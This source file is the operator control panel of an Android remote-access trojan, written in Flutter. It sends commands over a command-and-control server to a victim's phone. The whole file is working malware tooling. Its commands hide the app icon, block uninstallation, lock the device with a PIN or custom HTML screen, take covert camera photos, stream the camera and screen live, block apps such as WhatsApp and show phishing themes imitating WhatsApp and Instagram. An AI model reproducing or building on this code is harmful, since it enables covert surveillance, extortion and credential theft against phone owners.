// lib/control_panel.dart — INTEGRATED WITH control.dart LOGIC
// ignore_for_file: use_build_context_synchronously
import 'dart:async';
import 'dart:convert';
import 'dart:math';
import 'dart:typed_data';
import 'dart:ui';
import 'package:flutter/material.dart';
import 'package:flutter/services.dart';
import 'package:http/http.dart' as http;
import 'package:socket_io_client/socket_io_client.dart' as IO;
import 'package:font_awesome_flutter/font_awesome_flutter.dart';
import 'package:shared_preferences/shared_preferences.dart';
import 'config/app_config.dart';

// ═══════════════════════════════════════════════════════════════
// CONTROL CENTER PAGE — NEO BRUTALISM THEME
// Uses control.dart command schema:
//   POST /api/command/:deviceId  { command, value }
//   Socket event 'devices:update', 'command_response', 'camera:frame', 'screen:frame'
// ═══════════════════════════════════════════════════════════════

enum LogType { info, success, warning, error }

class LogEntry {
  final DateTime timestamp;
  final String message;
  final LogType type;
  LogEntry({required this.timestamp, required this.message, this.type = LogType.info});
}

class ControlCenterPage extends StatefulWidget {
  final Map<String, dynamic> device;
  final String operator;
  const ControlCenterPage({super.key, required this.device, required this.operator});
  @override
  State<ControlCenterPage> createState() => _ControlCenterPageState();
}

class _ControlCenterPageState extends State<ControlCenterPage> with SingleTickerProviderStateMixin {
  // ─── STATE ───
  final List<LogEntry> _executionLogs = [];
  late IO.Socket socket;
  bool _isProcessing = false;
  bool _isConnected = false;
  bool _isInit = false;
  String? _sessionKey;

  String _targetId = "unknown";
  String _targetModel = "COMMAND CENTER";
  Map<String, dynamic> _deviceData = {};

  // ─── ANIMATION ───
  late AnimationController _glowController;
  late AnimationController _rotateController;
  late Animation<double> _glowAnimation;
  late Animation<double> _rotateAnimation;

  // ─── THEME (NEO BRUTALISM) ───
  static const Color _bg = Color(0xFFFFF8E7);
  static const Color _ink = Color(0xFF111111);
  static const Color _white = Color(0xFFFFFFFF);
  static const Color _yellow = Color(0xFFFFD43B);
  static const Color _red = Color(0xFFFF5C5C);
  static const Color _blue = Color(0xFF4D96FF);
  static const Color _purple = Color(0xFFA78BFA);
  static const Color _green = Color(0xFF6EEB83);
  static const Color _orange = Color(0xFFFF9F43);
  static const Color _rose = Color(0xFFFF70A6);

  // ─── CONTROLLERS ───
  final ScrollController _logScrollController = ScrollController();
  final TextEditingController _customCommandController = TextEditingController();

  // ─── CAMERA / SCREEN STATE ───
  final StreamController<String> _cameraFrameStreamController = StreamController<String>.broadcast();
  bool _screenModalVisible = false;
  String _screenFrame = '';
  bool _screenLoading = true;

  // ─── CONTROL ITEMS (from control.dart schema) ───
  late List<Map<String, dynamic>> _controlItems;

  @override
  void initState() {
    super.initState();
    _initializeAnimations();
    _loadTokenAndInit();
    _initControlItems();
    _cameraFrameStreamController.stream.listen((_) {});
  }

  void _initializeAnimations() {
    _glowController = AnimationController(duration: const Duration(milliseconds: 2500), vsync: this)
      ..repeat(reverse: true);
    _glowAnimation = Tween<double>(begin: 0.3, end: 1.0).animate(
        CurvedAnimation(parent: _glowController, curve: Curves.easeInOutSine));
    _rotateController = AnimationController(duration: const Duration(seconds: 20), vsync: this)
      ..repeat();
    _rotateAnimation = Tween<double>(begin: 0, end: 1).animate(
        CurvedAnimation(parent: _rotateController, curve: Curves.linear));
  }

  Future<void> _loadTokenAndInit() async {
    final prefs = await SharedPreferences.getInstance();
    _sessionKey = prefs.getString("key");
    if (widget.device.isNotEmpty) {
      _targetId = widget.device['id']?.toString() ?? "unknown";
      _targetModel = widget.device['name']?.toString()
          ?? widget.device['model']?.toString() ?? "TARGET DEVICE";
      _deviceData = Map<String, dynamic>.from(widget.device);
    }
    _initSocket();
    _isInit = true;
  }

  void _initControlItems() {
    _controlItems = [
      // ── TOGGLE ──
      {'label': 'Flash', 'icon': Icons.flash_on, 'color': Colors.yellow,
       'command': 'flashlight', 'isToggle': true, 'isOn': _deviceData['flashlight'] ?? false, 'needsInput': false},
      {'label': 'Lock Device', 'icon': Icons.lock, 'color': Colors.purple,
       'command': 'lockDevice', 'isToggle': true, 'isOn': _deviceData['deviceLocked'] ?? false,
       'needsInput': true, 'inputHint': 'Pesan kunci (opsional)', 'inputType': 'text'},
      {'label': 'Lock V2 (HTML)', 'icon': Icons.lock_outline, 'color': Colors.indigo,
       'command': 'lockCustom', 'isToggle': true, 'isOn': false,
       'needsInput': true, 'inputHint': 'HTML untuk tampilan kunci', 'inputType': 'multiline'},
      {'label': 'Hide Icon', 'icon': Icons.visibility_off, 'color': Colors.orange,
       'command': 'hideIcon', 'isToggle': true, 'isOn': _deviceData['iconHidden'] ?? false, 'needsInput': false},
      {'label': 'Mute Volume', 'icon': Icons.volume_off, 'color': Colors.red,
       'command': 'muteVolume', 'isToggle': true, 'isOn': _deviceData['volumeMuted'] ?? false, 'needsInput': false},
      {'label': 'Anti Uninstall', 'icon': Icons.security, 'color': Colors.teal,
       'command': 'antiUninstall', 'isToggle': true, 'isOn': false, 'needsInput': false},

      // ── AKSI ──
      {'label': 'Stuck Layar', 'icon': Icons.touch_app, 'color': Colors.amber,
       'command': 'touchBlock', 'isToggle': false, 'needsInput': true,
       'inputHint': 'Durasi (0 = ∞)', 'inputType': 'number', 'extra': '{"duration": 0}'},
      {'label': 'TTS', 'icon': Icons.record_voice_over, 'color': Colors.purpleAccent,
       'command': 'ttsSpeak', 'isToggle': false, 'needsInput': true,
       'inputHint': 'Teks untuk diucapkan', 'inputType': 'text', 'extra': '{"lang":"id"}'},
      {'label': 'Foto Depan', 'icon': Icons.camera_front, 'color': Colors.cyan,
       'command': 'camera', 'isToggle': false, 'needsInput': false, 'extra': 'front'},
      {'label': 'Foto Belakang', 'icon': Icons.camera_rear, 'color': Colors.cyan,
       'command': 'camera', 'isToggle': false, 'needsInput': false, 'extra': 'back'},
      {'label': 'Live Cam Depan', 'icon': Icons.videocam, 'color': Colors.blueAccent,
       'command': 'liveCamera', 'isToggle': false, 'needsInput': false, 'extra': 'front'},
      {'label': 'Live Cam Belakang', 'icon': Icons.videocam, 'color': Colors.blueAccent,
       'command': 'liveCamera', 'isToggle': false, 'needsInput': false, 'extra': 'back'},
      {'label': 'Stop Camera', 'icon': Icons.stop_circle, 'color': Colors.red,
       'command': 'stopCamera', 'isToggle': false, 'needsInput': false},
      {'label': 'Stop Live Screen', 'icon': Icons.stop_screen_share, 'color': Colors.red,
       'command': 'stopScreen', 'isToggle': false, 'needsInput': false},
      {'label': 'Vibrate', 'icon': Icons.vibration, 'color': Colors.grey,
       'command': 'vibrate', 'isToggle': false, 'needsInput': false, 'extra': '500'},
      {'label': 'Toast', 'icon': Icons.message, 'color': Colors.amber,
       'command': 'showToast', 'isToggle': false, 'needsInput': true,
       'inputHint': 'Pesan toast', 'inputType': 'text', 'extra': 'Pesan dari C2!'},
      {'label': 'Spam Dialog', 'icon': Icons.chat, 'color': Colors.redAccent,
       'command': 'dialogSpam', 'isToggle': false, 'needsInput': true,
       'inputHint': 'Teks spam', 'inputType': 'text', 'extra': '{"text":"SPAM dari C2!"}'},
      {'label': 'Block App', 'icon': Icons.block, 'color': Colors.red,
       'command': 'blockApp', 'isToggle': false, 'needsInput': true,
       'inputHint': 'Package (com.whatsapp)', 'inputType': 'text'},
      {'label': 'Unblock App', 'icon': Icons.check_circle, 'color': Colors.green,
       'command': 'unblockApp', 'isToggle': false, 'needsInput': true,
       'inputHint': 'Package (com.whatsapp)', 'inputType': 'text'},
      {'label': 'Unblock All', 'icon': Icons.check_circle_outline, 'color': Colors.greenAccent,
       'command': 'unblockAll', 'isToggle': false, 'needsInput': false},
      {'label': 'Tema Phising', 'icon': Icons.color_lens, 'color': Colors.greenAccent,
       'command': 'changeTheme', 'isToggle': false, 'needsInput': true,
       'inputHint': 'whatsapp/instagram/etc', 'inputType': 'text', 'extra': 'whatsapp'},
      {'label': 'Live Screen', 'icon': Icons.screen_share, 'color': Colors.green,
       'command': 'screen', 'isToggle': false, 'needsInput': false, 'extra': 'start'},
    ];
  }

  void _initSocket() {
    try {
      socket = IO.io(
        AppConfig.baseUrl,
        IO.OptionBuilder()
            .setTransports(['websocket'])
            .setPath('/socket.io')
            .setQuery({'type': 'admin', 'id': 'ADMIN_PANEL', 'token': _sessionKey ?? ''})
            .enableAutoConnect()
            .build(),
      );

      socket.onConnect((_) {
        if (mounted) {
          setState(() => _isConnected = true);
          _addLog("C2 Link Established", LogType.success);
          _setupListeners();
        }
      });
      socket.onDisconnect((_) {
        if (mounted) {
          setState(() => _isConnected = false);
          _addLog("C2 Link Terminated", LogType.warning);
        }
      });
      socket.onConnectError((e) {
        if (mounted) {
          setState(() => _isConnected = false);
          _addLog("Connection Error: $e", LogType.error);
        }
      });
      socket.connect();
    } catch (e) {
      _addLog("Socket Init Failed: $e", LogType.error);
    }
  }

  void _setupListeners() {
    // ── CAMERA FRAME ──
    socket.on('camera:frame', (data) {
      if (data['deviceId'] == _targetId && data['frame'] != null) {
        _cameraFrameStreamController.add(data['frame']);
        _addLog("Camera frame received", LogType.info);
      }
    });

    // ── SCREEN FRAME ──
    socket.on('screen:frame', (data) {
      if (data['frame'] != null) {
        setState(() {
          _screenFrame = data['frame'];
          _screenLoading = false;
          _screenModalVisible = true;
        });
        _addLog("Screen frame received", LogType.info);
      }
    });

    // ── COMMAND RESPONSE ──
    socket.on('command_response', (data) {
      if (data['deviceId'] == _targetId) {
        final cmd = data['command']?.toString() ?? '';
        final status = data['status']?.toString() ?? '';
        _addLog("Response: $cmd → $status", LogType.info);

        setState(() {
          if (cmd == 'lockDevice') {
            _deviceData['deviceLocked'] = status == 'locked';
            _updateControlItemState('lockDevice', status == 'locked');
          } else if (cmd == 'unlockDevice') {
            _deviceData['deviceLocked'] = false;
            _updateControlItemState('lockDevice', false);
          } else if (cmd == 'hideIcon') {
            _updateControlItemState('hideIcon', status == 'hidden');
          } else if (cmd == 'muteVolume') {
            _updateControlItemState('muteVolume', status == 'muted');
          } else if (cmd == 'flashlight') {
            _updateControlItemState('flashlight', status == 'on');
          } else if (cmd == 'antiUninstall') {
            _updateControlItemState('antiUninstall', status == 'active');
          }
        });
      }
    });

    // ── DEVICES UPDATE ──
    socket.on('devices:update', (data) {
      if (mounted) {
        List<dynamic> targets = List<dynamic>.from(data);
        for (var t in targets) {
          if (t['id'] == _targetId) {
            setState(() => _deviceData = Map<String, dynamic>.from(t));
            break;
          }
        }
      }
    });
  }

  void _updateControlItemState(String command, bool value) {
    for (int i = 0; i < _controlItems.length; i++) {
      if (_controlItems[i]['command'] == command) {
        setState(() => _controlItems[i]['isOn'] = value);
        break;
      }
    }
  }

  // ─── COMMAND (control.dart style) ───
  Future<void> _sendCommand(String command, {String? extra}) async {
    if (!_isConnected) {
      _addLog("C2 Disconnected", LogType.warning);
      return;
    }
    if (_targetId == "unknown" || _targetId.isEmpty) {
      _addLog("Invalid Device ID!", LogType.error);
      return;
    }
    final prefs = await SharedPreferences.getInstance();
    final token = prefs.getString('key');
    if (token == null || token.isEmpty) {
      _addLog("Token missing! Re-login.", LogType.error);
      return;
    }

    setState(() => _isProcessing = true);
    try {
      final response = await http.post(
        Uri.parse("${AppConfig.baseUrl}/api/command/$_targetId"),
        headers: {
          "Content-Type": "application/json",
          "x-auth-token": token,
        },
        body: jsonEncode({
          "command": command,
          "value": extra ?? "",
        }),
      );
      if (response.statusCode == 200) {
        _addLog("EXEC: $command", LogType.success);
      } else if (response.statusCode == 401) {
        _addLog("Session expired! Re-login.", LogType.error);
      } else {
        _addLog("ERR: ${response.statusCode} for $command", LogType.error);
      }
    } catch (e) {
      _addLog("HTTP ERR: $e", LogType.error);
    } finally {
      if (mounted) setState(() => _isProcessing = false);
    }
  }

  void _addLog(String message, [LogType type = LogType.info]) {
    if (mounted) {
      setState(() {
        _executionLogs.insert(0, LogEntry(timestamp: DateTime.now(), message: message, type: type));
        if (_executionLogs.length > 100) _executionLogs.removeLast();
      });
      WidgetsBinding.instance.addPostFrameCallback((_) {
        if (_logScrollController.hasClients) {
          _logScrollController.animateTo(0,
              duration: const Duration(milliseconds: 200), curve: Curves.easeOut);
        }
      });
    }
  }

  // ─── ACTION HANDLERS (from control.dart) ───
  Future<void> _handleActionTap(Map<String, dynamic> item) async {
    final command = item['command'];
    final needsInput = item['needsInput'] ?? false;
    final inputHint = item['inputHint'] ?? '';
    final inputType = item['inputType'] ?? 'text';
    final extra = item['extra'] ?? '';

    if (command == "camera") {
      _sendCommand('camera', extra: extra.isNotEmpty ? extra : 'front');
      _addLog("Screenshot requested (${extra.isEmpty ? 'front' : extra})", LogType.info);
      return;
    }
    if (command == "liveCamera") {
      _sendCommand('liveCamera', extra: extra.isNotEmpty ? extra : 'front');
      _addLog("Live camera started (${extra.isEmpty ? 'front' : extra})", LogType.info);
      _showLiveCameraDialog();
      return;
    }
    if (command == "stopCamera") {
      _sendCommand('camera', extra: 'stop');
      _addLog("Stop camera command sent", LogType.info);
      return;
    }
    if (command == "stopScreen") {
      _sendCommand('screen', extra: 'stop');
      _addLog("Stop screen command sent", LogType.info);
      return;
    }

    if (needsInput) {
      String? input;
      if (command == 'lockDevice') {
        input = await _showLockDeviceDialog();
      } else {
        input = await _showInputDialog(
          title: "Input untuk ${item['label']}",
          hint: inputHint,
          multiline: inputType == 'multiline',
          keyboardType: inputType == 'number' ? TextInputType.number : TextInputType.text,
          initialValue: extra,
        );
      }
      if (input == null) return;
      _sendCommand(command, extra: input);
    } else {
      _sendCommand(command, extra: extra);
    }
  }

  // ─── LOCK DEVICE DIALOG (from control.dart) ───
  Future<String?> _showLockDeviceDialog() async {
    String pin = '';
    String lockTitle = '';
    String errorMessage = '';
    return showDialog<String>(
      context: context,
      barrierDismissible: false,
      builder: (context) => StatefulBuilder(
        builder: (context, setDialogState) => AlertDialog(
          backgroundColor: _white,
          shape: RoundedRectangleBorder(
            borderRadius: BorderRadius.circular(4),
            side: const BorderSide(color: _ink, width: 3),
          ),
          title: const Text('SET DEVICE LOCK',
              style: TextStyle(color: _ink, fontSize: 18, fontWeight: FontWeight.w900,
                  letterSpacing: 2), textAlign: TextAlign.center),
          content: SingleChildScrollView(
            child: Column(mainAxisSize: MainAxisSize.min, children: [
              Text('MASUKKAN PIN & JUDUL LOCK',
                  style: TextStyle(color: _ink.withOpacity(0.5), fontSize: 10, letterSpacing: 2),
                  textAlign: TextAlign.center),
              const SizedBox(height: 16),
              Align(alignment: Alignment.centerLeft, child: Text('PIN 4 ANGKA',
                  style: TextStyle(color: _ink.withOpacity(0.5), fontSize: 11,
                      fontWeight: FontWeight.w700, letterSpacing: 1))),
              const SizedBox(height: 8),
              Row(mainAxisAlignment: MainAxisAlignment.center,
                children: List.generate(4, (index) => Container(
                  width: 52, height: 60,
                  margin: const EdgeInsets.symmetric(horizontal: 5),
                  decoration: BoxDecoration(
                    border: Border.all(color: _ink.withOpacity(0.3), width: 2),
                    borderRadius: BorderRadius.circular(8),
                    color: _bg,
                  ),
                  child: Center(child: Text(index < pin.length ? '●' : '—',
                      style: TextStyle(color: _ink, fontSize: index < pin.length ? 20 : 24,
                          fontWeight: FontWeight.bold))),
                )),
              ),
              const SizedBox(height: 12),
              TextField(
                inputFormatters: [FilteringTextInputFormatter.digitsOnly,
                    LengthLimitingTextInputFormatter(4)],
                keyboardType: TextInputType.number,
                onChanged: (v) => setDialogState(() { pin = v; errorMessage = ''; }),
                style: const TextStyle(color: Colors.transparent),
                decoration: const InputDecoration(border: InputBorder.none,
                    contentPadding: EdgeInsets.zero),
              ),
              if (errorMessage.isNotEmpty)
                Padding(padding: const EdgeInsets.symmetric(vertical: 8),
                  child: Text(errorMessage,
                      style: const TextStyle(color: _red, fontSize: 10, fontWeight: FontWeight.bold))),
              const SizedBox(height: 8),
              Align(alignment: Alignment.centerLeft, child: Text('JUDUL / PESAN LOCK',
                  style: TextStyle(color: _ink.withOpacity(0.5), fontSize: 11,
                      fontWeight: FontWeight.w700, letterSpacing: 1))),
              const SizedBox(height: 8),
              TextField(
                onChanged: (v) => setDialogState(() => lockTitle = v),
                maxLength: 60,
                decoration: InputDecoration(
                  hintText: 'Contoh: Sistem Terkunci...',
                  hintStyle: TextStyle(color: _ink.withOpacity(0.3), fontSize: 12),
                  counterText: '',
                  filled: true, fillColor: _bg,
                  border: OutlineInputBorder(borderRadius: BorderRadius.circular(4),
                      borderSide: const BorderSide(color: _ink, width: 2)),
                  enabledBorder: OutlineInputBorder(borderRadius: BorderRadius.circular(4),
                      borderSide: const BorderSide(color: _ink, width: 2)),
                  focusedBorder: OutlineInputBorder(borderRadius: BorderRadius.circular(4),
                      borderSide: const BorderSide(color: _ink, width: 2)),
                ),
                style: const TextStyle(color: _ink, fontSize: 13),
              ),
            ]),
          ),
          actions: [
            TextButton(
              onPressed: () => Navigator.pop(context, null),
              child: const Text("BATAL", style: TextStyle(color: _ink)),
            ),
            ElevatedButton(
              style: ElevatedButton.styleFrom(backgroundColor: _red, foregroundColor: _ink),
              onPressed: () {
                if (pin.length != 4) {
                  setDialogState(() => errorMessage = 'PIN harus 4 angka!');
                  return;
                }
                final lockData = jsonEncode({
                  'pin': pin,
                  'title': lockTitle.trim().isEmpty ? 'Perangkat Terkunci' : lockTitle.trim(),
                });
                Navigator.pop(context, lockData);
              },
              child: const Text("LOCK DEVICE", style: TextStyle(fontWeight: FontWeight.w900)),
            ),
          ],
        ),
      ),
    );
  }

  Future<String?> _showInputDialog({
    required String title,
    required String hint,
    String initialValue = '',
    bool multiline = false,
    TextInputType keyboardType = TextInputType.text,
  }) async {
    final controller = TextEditingController(text: initialValue);
    return showDialog<String>(
      context: context,
      builder: (context) => Dialog(
        backgroundColor: Colors.transparent,
        child: _neoCard(
          child: Padding(
            padding: const EdgeInsets.all(20),
            child: Column(mainAxisSize: MainAxisSize.min, children: [
              Text(title, style: const TextStyle(color: _ink, fontSize: 16, fontWeight: FontWeight.w900)),
              const SizedBox(height: 16),
              Container(
                decoration: BoxDecoration(color: _bg, borderRadius: BorderRadius.circular(4),
                    border: Border.all(color: _ink, width: 2)),
                child: TextField(
                  controller: controller,
                  maxLines: multiline ? 10 : 1,
                  keyboardType: keyboardType,
                  style: const TextStyle(color: _ink, fontSize: 13),
                  decoration: InputDecoration(
                    hintText: hint,
                    hintStyle: TextStyle(color: _ink.withOpacity(0.3)),
                    border: InputBorder.none,
                    contentPadding: const EdgeInsets.all(12),
                  ),
                ),
              ),
              const SizedBox(height: 16),
              Row(mainAxisAlignment: MainAxisAlignment.end, children: [
                TextButton(onPressed: () => Navigator.pop(context, null),
                    child: const Text("BATAL", style: TextStyle(color: _ink))),
                const SizedBox(width: 8),
                ElevatedButton(
                  style: ElevatedButton.styleFrom(backgroundColor: _yellow, foregroundColor: _ink),
                  onPressed: () => Navigator.pop(context, controller.text.trim()),
                  child: const Text("KIRIM", style: TextStyle(fontWeight: FontWeight.w900)),
                ),
              ]),
            ]),
          ),
        ),
      ),
    );
  }

  // ─── LIVE CAMERA DIALOG (socket-based) ───
  void _showLiveCameraDialog() {
    showDialog(
      context: context,
      barrierDismissible: false,
      builder: (context) => Dialog(
        backgroundColor: Colors.transparent,
        child: _neoCard(
          child: Container(
            padding: const EdgeInsets.all(16),
            child: Column(mainAxisSize: MainAxisSize.min, children: [
              Row(children: [
                Container(
                  padding: const EdgeInsets.all(8),
                  decoration: BoxDecoration(color: _green, borderRadius: BorderRadius.circular(4),
                      border: Border.all(color: _ink, width: 2)),
                  child: const Icon(Icons.videocam, color: _ink, size: 18),
                ),
                const SizedBox(width: 12),
                const Text("LIVE CAMERA", style: TextStyle(color: _ink, fontSize: 14,
                    fontWeight: FontWeight.w900, letterSpacing: 2)),
                const Spacer(),
                const SizedBox(width: 14, height: 14,
                    child: CircularProgressIndicator(strokeWidth: 2, color: _ink)),
              ]),
              const SizedBox(height: 12),
              SizedBox(
                height: 280,
                child: StreamBuilder<String>(
                  stream: _cameraFrameStreamController.stream,
                  builder: (context, snapshot) {
                    if (!snapshot.hasData) {
                      return Container(
                        decoration: BoxDecoration(color: _bg, borderRadius: BorderRadius.circular(4),
                            border: Border.all(color: _ink, width: 2)),
                        child: Center(child: Column(mainAxisAlignment: MainAxisAlignment.center,
                            children: [
                          const Icon(Icons.wifi, color: _ink, size: 40),
                          const SizedBox(height: 10),
                          Text("Connecting to stream...",
                              style: TextStyle(color: _ink.withOpacity(0.5), fontSize: 11)),
                        ])),
                      );
                    }
                    try {
                      String data = snapshot.data!;
                      if (data.contains(',')) data = data.split(',').last;
                      final bytes = base64Decode(data.replaceAll(RegExp(r'\s+'), ''));
                      return ClipRRect(borderRadius: BorderRadius.circular(4),
                          child: Image.memory(bytes, fit: BoxFit.contain, gaplessPlayback: true));
                    } catch (_) {
                      return Container(color: _bg,
                        child: const Center(child: Text("Invalid frame",
                            style: TextStyle(color: _ink))));
                    }
                  },
                ),
              ),
              const SizedBox(height: 12),
              Align(alignment: Alignment.centerRight,
                child: ElevatedButton(
                  style: ElevatedButton.styleFrom(backgroundColor: _red, foregroundColor: _ink),
                  onPressed: () {
                    _sendCommand('camera', extra: 'stop');
                    Navigator.pop(context);
                  },
                  child: const Text("STOP STREAM", style: TextStyle(fontWeight: FontWeight.w900)),
                ),
              ),
            ]),
          ),
        ),
      ),
    );
  }

  // ─── NEO CARD HELPER ───
  Widget _neoCard({required Widget child}) {
    return Container(
      decoration: BoxDecoration(
        color: _white,
        borderRadius: BorderRadius.circular(4),
        border: Border.all(color: _ink, width: 3),
        boxShadow: const [BoxShadow(color: _ink, offset: Offset(6, 6))],
      ),
      child: child,
    );
  }

  // ─── UI: TOP HEADER ───
  Widget _buildTopHeader() {
    return Container(
      padding: EdgeInsets.only(top: MediaQuery.of(context).padding.top + 12,
          left: 16, right: 16, bottom: 12),
      decoration: BoxDecoration(color: _bg,
          border: Border(bottom: BorderSide(color: _ink, width: 3))),
      child: Row(children: [
        GestureDetector(
          onTap: () => Navigator.pop(context),
          child: Container(
            width: 45, height: 45,
            decoration: BoxDecoration(color: _white, borderRadius: BorderRadius.circular(4),
                border: Border.all(color: _ink, width: 3),
                boxShadow: const [BoxShadow(color: _ink, offset: Offset(3, 3))]),
            child: const Icon(Icons.arrow_back_ios_new, color: _ink, size: 18),
          ),
        ),
        const SizedBox(width: 16),
        Container(
          width: 55, height: 55,
          decoration: BoxDecoration(color: _blue, borderRadius: BorderRadius.circular(4),
              border: Border.all(color: _ink, width: 3),
              boxShadow: const [BoxShadow(color: _ink, offset: Offset(3, 3))]),
          child: const Icon(Icons.phone_android, color: _ink, size: 28),
        ),
        const SizedBox(width: 16),
        Expanded(child: Column(crossAxisAlignment: CrossAxisAlignment.start, children: [
          Text("NCR- ${_targetModel.split(' ').first.toUpperCase()}",
              style: const TextStyle(color: _ink, fontWeight: FontWeight.w900,
                  fontSize: 15, letterSpacing: 2)),
          const SizedBox(height: 2),
          Text(_targetId.length > 10 ? _targetId.substring(0, 10).toUpperCase() : _targetId.toUpperCase(),
              style: const TextStyle(color: _ink, fontSize: 13, fontWeight: FontWeight.w700)),
        ])),
        Container(
          width: 45, height: 45,
          decoration: BoxDecoration(color: _isConnected ? _green : _red,
              border: Border.all(color: _ink, width: 3), borderRadius: BorderRadius.circular(4)),
          child: Icon(_isConnected ? Icons.link : Icons.link_off, color: _ink, size: 18),
        ),
      ]),
    );
  }

  // ─── UI: CONTROL GRID ───
  Widget _buildControlGrid() {
    return GridView.builder(
      shrinkWrap: true,
      physics: const NeverScrollableScrollPhysics(),
      padding: const EdgeInsets.all(12),
      gridDelegate: const SliverGridDelegateWithFixedCrossAxisCount(
        crossAxisCount: 2, crossAxisSpacing: 10, mainAxisSpacing: 10, childAspectRatio: 1.1,
      ),
      itemCount: _controlItems.length,
      itemBuilder: (context, index) {
        final item = _controlItems[index];
        return item['isToggle'] == true ? _buildToggleCard(item) : _buildActionCard(item);
      },
    );
  }

  Widget _buildToggleCard(Map<String, dynamic> item) {
    final isOn = item['isOn'] ?? false;
    return Container(
      padding: const EdgeInsets.all(12),
      decoration: BoxDecoration(
        color: _white, borderRadius: BorderRadius.circular(4),
        border: Border.all(color: _ink, width: 3),
        boxShadow: const [BoxShadow(color: _ink, offset: Offset(4, 4))],
      ),
      child: Column(crossAxisAlignment: CrossAxisAlignment.start, children: [
        Row(mainAxisAlignment: MainAxisAlignment.spaceBetween, children: [
          Container(
            width: 40, height: 40,
            decoration: BoxDecoration(color: _bg, borderRadius: BorderRadius.circular(4),
                border: Border.all(color: _ink, width: 2)),
            child: Icon(item['icon'], color: item['color'], size: 22),
          ),
          Transform.scale(
            scale: 0.8,
            child: Switch(
              value: isOn,
              onChanged: (val) async {
                if (item['needsInput'] == true && val == true) {
                  String? input;
                  if (item['command'] == 'lockDevice') {
                    input = await _showLockDeviceDialog();
                  } else {
                    input = await _showInputDialog(
                      title: "Input untuk ${item['label']}",
                      hint: item['inputHint'] ?? '',
                      multiline: item['inputType'] == 'multiline',
                    );
                  }
                  if (input == null) return;
                  _sendCommand(item['command'], extra: input);
                } else if (item['needsInput'] == true && val == false) {
                  _sendCommand(item['command'] == 'lockDevice' || item['command'] == 'lockCustom'
                      ? 'unlockDevice' : item['command'], extra: 'false');
                } else {
                  _sendCommand(item['command'], extra: val.toString());
                }
                setState(() => _updateControlItemState(item['command'], val));
              },
              activeColor: _green,
              activeTrackColor: _green.withOpacity(0.3),
              inactiveThumbColor: _ink.withOpacity(0.4),
            ),
          ),
        ]),
        const Spacer(),
        Text(item['label'], style: const TextStyle(color: _ink, fontSize: 13,
            fontWeight: FontWeight.w900)),
        const SizedBox(height: 2),
        Text(isOn ? "ON" : "OFF", style: TextStyle(color: _ink.withOpacity(0.5), fontSize: 10,
            fontWeight: FontWeight.w700)),
      ]),
    );
  }

  Widget _buildActionCard(Map<String, dynamic> item) {
    return GestureDetector(
      onTap: () => _handleActionTap(item),
      child: Container(
        padding: const EdgeInsets.all(12),
        decoration: BoxDecoration(
          color: _white, borderRadius: BorderRadius.circular(4),
          border: Border.all(color: _ink, width: 3),
          boxShadow: const [BoxShadow(color: _ink, offset: Offset(4, 4))],
        ),
        child: Column(crossAxisAlignment: CrossAxisAlignment.start, children: [
          Container(
            width: 40, height: 40,
            decoration: BoxDecoration(color: _bg, borderRadius: BorderRadius.circular(4),
                border: Border.all(color: _ink, width: 2)),
            child: Icon(item['icon'], color: item['color'], size: 22),
          ),
          const Spacer(),
          Text(item['label'], style: const TextStyle(color: _ink, fontSize: 13,
              fontWeight: FontWeight.w900), maxLines: 2, overflow: TextOverflow.ellipsis),
          const SizedBox(height: 2),
          Text("TAP", style: TextStyle(color: _ink.withOpacity(0.5), fontSize: 10,
              fontWeight: FontWeight.w700)),
        ]),
      ),
    );
  }

  // ─── UI: TERMINAL ───
  Widget _buildTerminalLogs() {
    return Container(
      height: 140,
      margin: const EdgeInsets.all(12),
      decoration: BoxDecoration(
        color: _white, borderRadius: BorderRadius.circular(4),
        border: Border.all(color: _ink, width: 3),
        boxShadow: const [BoxShadow(color: _ink, offset: Offset(4, 4))],
      ),
      child: ListView.builder(
        controller: _logScrollController,
        reverse: true,
        padding: const EdgeInsets.all(10),
        itemCount: _executionLogs.length,
        itemBuilder: (context, i) {
          final log = _executionLogs[_executionLogs.length - 1 - i];
          return Padding(
            padding: const EdgeInsets.symmetric(vertical: 2),
            child: Row(crossAxisAlignment: CrossAxisAlignment.start, children: [
              Text("[${_formatTime(log.timestamp)}]",
                  style: TextStyle(color: _ink.withOpacity(0.4), fontSize: 9,
                      fontFamily: 'monospace')),
              const SizedBox(width: 8),
              Expanded(child: Text(log.message,
                  style: TextStyle(color: _getLogColor(log.type), fontSize: 10,
                      fontFamily: 'monospace'))),
            ]),
          );
        },
      ),
    );
  }

  String _formatTime(DateTime time) => "${time.hour.toString().padLeft(2, '0')}:"
      "${time.minute.toString().padLeft(2, '0')}:${time.second.toString().padLeft(2, '0')}";

  Color _getLogColor(LogType type) {
    switch (type) {
      case LogType.success: return Colors.green.shade700;
      case LogType.error: return _red;
      case LogType.warning: return _orange;
      default: return _ink.withOpacity(0.7);
    }
  }

  @override
  void dispose() {
    _glowController.dispose();
    _rotateController.dispose();
    _logScrollController.dispose();
    _customCommandController.dispose();
    _cameraFrameStreamController.close();
    try { socket.disconnect(); socket.dispose(); } catch (_) {}
    super.dispose();
  }

  @override
  Widget build(BuildContext context) {
    return Scaffold(
      backgroundColor: _bg,
      body: Column(children: [
        _buildTopHeader(),
        Expanded(
          child: _targetId == "unknown"
              ? const Center(child: Text("PILIH DEVICE DULU CUY!",
                  style: TextStyle(color: _ink, fontSize: 18, fontWeight: FontWeight.w900)))
              : ListView(children: [
                  _buildControlGrid(),
                  _buildTerminalLogs(),
                  const SizedBox(height: 20),
                ]),
        ),
      ]),
    );
  }
}